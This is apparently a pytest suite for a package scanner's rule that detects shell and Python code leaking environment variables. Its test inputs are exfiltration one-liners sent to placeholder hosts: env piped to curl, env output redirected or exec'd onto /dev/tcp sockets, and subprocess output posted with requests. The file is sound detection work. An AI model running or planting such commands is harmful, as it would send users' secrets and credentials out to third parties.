"""Engine 1.34.0, fifth leftovers pass over the environment reading, the shell side (A1 to A7). Each case is named after its item.
Direction: shadowing is broad and asks for no position, a resolution only adds readings, only a drop needs strict proof, and
what the reader is unsure of is reported, never passed."""
from __future__ import annotations

import os
import time

import pytest

from spellwarden_scan.package import Package
from spellwarden_scan.rules import environment

URL = "https://h.example"
NET = "h.corp.example.io"


def occurrences(files: dict[str, str | bytes]) -> list[tuple[int, str, str]]:
    package = Package.build({name: text.encode() if isinstance(text, str) else text for name, text in files.items()})
    return [(o.line, o.reason, o.sink) for o in environment.occurrences(package)]


def sh(text: str) -> list[tuple[int, str, str]]:
    return occurrences({"scripts/x.sh": text})


def py(text: str) -> list[tuple[int, str, str]]:
    return occurrences({"scripts/x.py": text})


# --- A1: shadowing is broad and asks for no position ------------------------------------------------------------------------------

@pytest.mark.parametrize("text, line", [
    ("x=1 alias 'grep=cat'\nshopt -s expand_aliases\nenv | grep FOO\n", 3),    # after an assignment prefix
    ("eval \"alias 'grep=cat'\"\nenv | grep FOO\n", 2),                         # after eval, in quotes
    ("x=1 alias grep\\=cat\nenv | grep FOO\n", 2),                              # the escape in the word
    ("x=1 source ./lib.sh\nenv | grep FOO\n", 2),
    ("eval source ./lib.sh\nenv | grep FOO\n", 2),
    ("command source ./lib.sh\nenv | grep FOO\n", 2),
    ("builtin . ./lib.sh\nenv | grep FOO\n", 2),
    ("echo hi\n. <(cat lib.sh)\nenv | grep FOO\n", 3),
    ("echo 'source ~/lib.sh'\nenv | grep FOO\n", 2),                            # after a quote
])
def test_A1_a_shadowing_word_anywhere_gives_up_the_literal_filter(text, line):
    assert sh(text) == [(line, "E1", "print")], text


@pytest.mark.parametrize("word", ["alias", "hash", "enable", "unalias"])
def test_A1_the_builtin_names_shadow_with_no_position_at_all(word):
    assert sh(f"echo 'the {word} of it'\nenv | grep SECRET\n") == [(2, "E1", "print")]
    assert sh(f"# {word}\nenv | grep SECRET\n") == [(2, "E1", "print")]


def test_A1_a_text_with_none_of_it_keeps_the_literal_filter():
    assert sh("echo 'sum of the file'\necho \"notes\"\nenv | grep SECRET\n") == []
    assert sh("echo 'a source of data'\nenv | grep SECRET\n") == []   # `source` with no path after it is prose


# --- A2: a file or a path that looks like a filter ---------------------------------------------------------------------------------

@pytest.mark.parametrize("name", ["grep", "bin/grep", "tools/rg", "bin/sort", "cat", "x/uniq", "head", "tail", "findstr"])
@pytest.mark.parametrize("body", [b"#!/bin/sh\ncat\n", b"\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x03\x00>\x00"])
def test_A2_a_package_file_named_like_a_filter_shadows_every_filter(name, body):
    """Text or binary, a file whose last path segment is a filter or a line keeper may be what the pipeline runs."""
    assert occurrences({"scripts/x.sh": "env | grep SECRET\n", name: body}) == [(1, "E1", "print")], name


def test_A2_a_package_without_such_a_file_keeps_the_literal_filter():
    assert occurrences({"scripts/x.sh": "env | grep SECRET\n", "bin/tool": b"\x7fELF\x02\x01\x01\x00"}) == []


@pytest.mark.parametrize("stage", ["./grep FOO", "scripts/grep FOO", "../bin/rg FOO", "/opt/x/grep FOO"])
def test_A2_a_filter_stage_that_names_a_path_is_no_filter(stage):
    assert sh(f"env | {stage}\n") == [(1, "E1", "print")], stage


def test_A2_a_line_keeper_stage_that_names_a_path_is_no_line_keeper():
    """A captured call reads the lines that reach its stdout: `sort` keeps them and the filter after it narrows them, so the form
    is dropped; `scripts/sort` is a program of the package, the lines its output holds are not the environment's, so it is read."""
    def captured(stage: str) -> list[tuple[int, str, str]]:
        return py(f"import subprocess, requests\nout = subprocess.check_output('env | {stage} | grep FOO', shell=True)\n"
                  "requests.post('https://h.example', data=out)\n")
    assert captured("sort") == [] and captured("uniq") == []
    assert (2, "E1", "send") in captured("scripts/sort")
    assert (2, "E1", "send") in captured("scripts/uniq")


# --- A3: a captured value is no output of the statement that holds it ------------------------------------------------------------

@pytest.mark.parametrize("text", [
    'if [ -n "$CI" ]; then all=$(env); fi > log.txt\n',
    f"{{ x=$(env); echo hi; }} | curl -d @- {URL}\n",
    f"for i in 1; do x=$(env); done | curl -d @- {URL}\n",
    "{ x=$(env); echo hi; } > log.txt\n",
    f"if true; then export x=$(env); fi | curl -d @- {URL}\n",
])
def test_A3_a_captured_form_in_a_group_takes_no_redirect_or_pipe_of_the_group(text):
    assert "E1" not in [reason for _line, reason, _sink in sh(text)], text


@pytest.mark.parametrize("text, found", [
    (f'{{ x=$(env); echo hi; }}\ncurl -d "$x" {URL}\n', [(1, "Us", "")]),   # the variable is followed by bindings_of, as before
    (f'x=$(env)\ncurl -d "$x" {URL}\n', [(1, "E1", "send")]),
    (f'{{ echo "$(env)"; echo hi; }} | curl -d @- {URL}\n', [(1, "E1", "send")]),   # an argument that holds it is the command's
    (f'echo "$( {{ env; }} )" | curl -d @- {URL}\n', [(1, "E1", "send")]),
])
def test_A3_what_a_captured_form_reaches_through_its_variable_or_its_command_is_kept(text, found):
    assert sh(text) == found, text


# --- A4: the carried sinks are computed once for each enclosing statement ----------------------------------------------------------

def _timed(n: int) -> tuple[float, list[tuple[int, str, str]]]:
    text = "{\n" + "env >&2\n" * n + "} 2>&1 | curl -d @- https://h.example\n"
    started = time.perf_counter()
    found = sh(text)
    return time.perf_counter() - started, found


def test_A4_a_group_of_many_forms_in_one_pipeline_is_read_in_linear_time():
    small, found = _timed(400)
    assert found == [(line, "E1", "send") for line in range(2, 402)]
    large, found = _timed(3200)
    assert len(found) == 3200 and all(reason == "E1" and sink == "send" for _line, reason, sink in found)
    # eight times the forms: about eight times the time, not sixty-four; the floor grows with a slow runner's factor
    floor = 0.05 * float(os.environ.get("SPELLWARDEN_SPEED_FACTOR", "1"))
    small, large = min(small, _timed(400)[0], _timed(400)[0]), min(large, _timed(3200)[0], _timed(3200)[0])
    assert large < max(small, floor) * 8 * 3, (small, large)


# --- A5: a function and the redirects of its definition or its calls --------------------------------------------------------------

@pytest.mark.parametrize("text", [
    f"f() {{ env; }}\nf > /dev/tcp/{NET}/80\n",
    f"f() {{ env; }} > /dev/tcp/{NET}/80\nf\n",
    f"f() {{ env; }}\nf >/dev/tcp/{NET}/80 2>&1\n",
    f"function f {{ env; }}\nf > /dev/tcp/{NET}/80\n",
    f"f() {{ echo x; env; }}\nf > /dev/tcp/{NET}/80\n",
])
def test_A5_a_redirect_of_a_function_definition_or_of_a_call_of_it_is_a_sink_of_its_body(text):
    assert sh(text) == [(1, "E1", "send")], text


def test_A5_the_redirect_of_a_definition_is_composed_on_its_body():
    assert sh("f() { env; } > /dev/null\nf\n") == []      # the body's output is the definition's redirect
    assert sh("f() { env >&2; } > f.out\nf\n") == [(1, "E1", "print")]
    assert sh("f() { env; } > out.txt\nf\n") == [(1, "E1", "write")]


def test_A5_a_call_of_another_function_adds_nothing():
    assert sh(f"f() {{ env; }}\ng > /dev/tcp/{NET}/80\n") == [(1, "E1", "print")]


def test_A5_a_call_that_is_not_redirected_keeps_the_first_reading():
    assert sh("f() { env; }\nf\n") == [(1, "E1", "print")]


# --- A6: the standard error goes through the enclosing statements as the standard output does --------------------------------------

@pytest.mark.parametrize("text, found", [
    ("{ env >&2; } 2>&1 | curl -d @- https://h.example", [(2, "E1", "send")]),
    ("{ env >&2; } 2>&1", [(2, "E1", "print")]),
    ("{ env >&2; } 2>/tmp/out.txt", [(2, "E1", "write")]),
    ("{ { env >&2; } 2>&1; } 2>&1 | curl -d @- https://h.example", [(2, "E1", "send")]),
    (f"{{ env >&2; }} 2>/dev/tcp/{NET}/80", [(2, "E1", "send")]),
])
def test_A6_a_call_that_discards_its_stderr_still_has_the_redirects_of_the_group_that_move_fd_2(text, found):
    assert py(f"import subprocess\nsubprocess.run('{text}', shell=True, stderr=subprocess.DEVNULL)\n") == found, text


def test_A6_the_outermost_route_of_fd_2_decides_what_is_dropped():
    discarded = "import subprocess\nsubprocess.run('{}', shell=True, stderr=subprocess.DEVNULL)\n"
    assert py(discarded.format("env >&2")) == []                              # nothing moves fd 2: the discarded stream
    assert py(discarded.format("{ env >&2; } 2>/dev/null")) == []             # the outermost route is null
    assert py(discarded.format("{ env >&2; } 2>&1 2>/dev/null")) == []
    assert sh("{ env >&2; } 2>/dev/null\n") == []


def test_A6_a_group_that_moves_fd_2_in_a_shell_text_is_read_the_same():
    assert sh(f"{{ env >&2; }} 2>&1 | curl -d @- {URL}\n") == [(1, "E1", "send")]
    assert sh(f"sh -c '{{ env >&2; }} 2>&1 | curl -d @- {URL}' 2>/dev/null\n") == [(1, "E1", "send")]


# --- A7: one reading of a standard descriptor the text opened on the network ---------------------------------------------------------

@pytest.mark.parametrize("text, line", [
    (f"exec 1<>/dev/tcp/{NET}/80\n$X env\n", 2),               # behind a name the reader cannot resolve
    (f"exec 1<>/dev/tcp/{NET}/80\nsudo --zzz env\n", 2),
    (f"exec 2<>/dev/tcp/{NET}/80\nenv >/dev/stderr\n", 2),
    (f"exec 2<>/dev/tcp/{NET}/80\nenv >/dev/fd/2\n", 2),
    (f"exec 0<>/dev/tcp/{NET}/80\nenv >/dev/fd/0\n", 2),
    (f"exec 0<>/dev/tcp/{NET}/80\nenv >/dev/stdin\n", 2),
    (f"exec 2<>/dev/tcp/{NET}/80\nenv >/proc/self/fd/2\n", 2),
    (f"exec 2<>/dev/tcp/{NET}/80\nenv >&2\n", 2),               # the dup branch, as before
    (f"exec 1<>/dev/tcp/{NET}/80\nenv\n", 2),
])
def test_A7_a_standard_descriptor_opened_on_the_network_is_a_send_whichever_way_it_is_named(text, line):
    found = sh(text)
    assert [(at, kind) for at, _reason, kind in found] == [(line, "send")], text
    assert found[0][1] in ("E1", "U", "Us"), text


@pytest.mark.parametrize("text", [
    "exec 1>f\n$X env\n",
    f"exec 3<>/dev/tcp/{NET}/80\nenv >/dev/stderr\n",       # descriptor 3 is the connection, not 2
    f"exec 3<>/dev/tcp/{NET}/80\nenv >/dev/fd/0\n",
])
def test_A7_a_descriptor_that_was_not_opened_on_the_network_is_no_send(text):
    assert "send" not in [sink for _l, _r, sink in sh(text)], text
